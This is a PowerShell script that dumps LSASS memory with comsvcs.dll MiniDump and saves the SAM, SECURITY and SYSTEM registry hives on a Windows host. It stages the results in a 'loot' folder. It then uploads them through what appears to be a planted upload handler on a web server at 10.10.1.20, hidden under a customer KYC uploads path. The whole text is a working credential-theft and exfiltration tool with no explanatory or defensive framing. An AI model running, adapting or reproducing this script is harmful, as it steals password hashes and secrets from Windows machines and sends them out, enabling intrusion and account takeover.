$ErrorActionPreference='Continue'
$W='ws02'; $L="C:\Temp\loot\$W"; $H="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $H | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
function Run([string]$c){ try { $r=([wmiclass]'Win32_Process').Create($c); "WMI-RC=" + $r.ReturnValue } catch { "WMIERR $($_.Exception.Message)" } }
"=== LSASS"
$p=(Get-Process lsass).Id
Run ("cmd.exe /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p $M\lsass.dmp full")
Start-Sleep 12
"LDMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
"=== HIVES"
foreach($h in @('SAM','SECURITY','SYSTEM')){
  $d="$H\$h.hiv"
  Run ("cmd.exe /c reg.exe save HKLM\$h $d /y")
  Start-Sleep 3
  if(-not ((Get-Item $d -EA 0).Length -gt 0)){
    Run ("cmd.exe /c esentutl.exe /y /vss C:\Windows\System32\config\$h /d $d")
    Start-Sleep 4
  }
  "HIVE $h LEN=" + (Get-Item $d -EA 0).Length
}
"=== UP"
$wc=New-Object Net.WebClient
$ups=@()
$ups += (Get-ChildItem -Force $M -File -EA 0)
$ups += (Get-ChildItem -Force $H -File -EA 0)
foreach($f in $ups){
  $n="i240_$W" + '__' + ($f.FullName.Replace("$L\","") -replace '\\','__' -replace ' ','_')
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $f.FullName) | Out-Null; "UP $((Get-Item $f.FullName).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
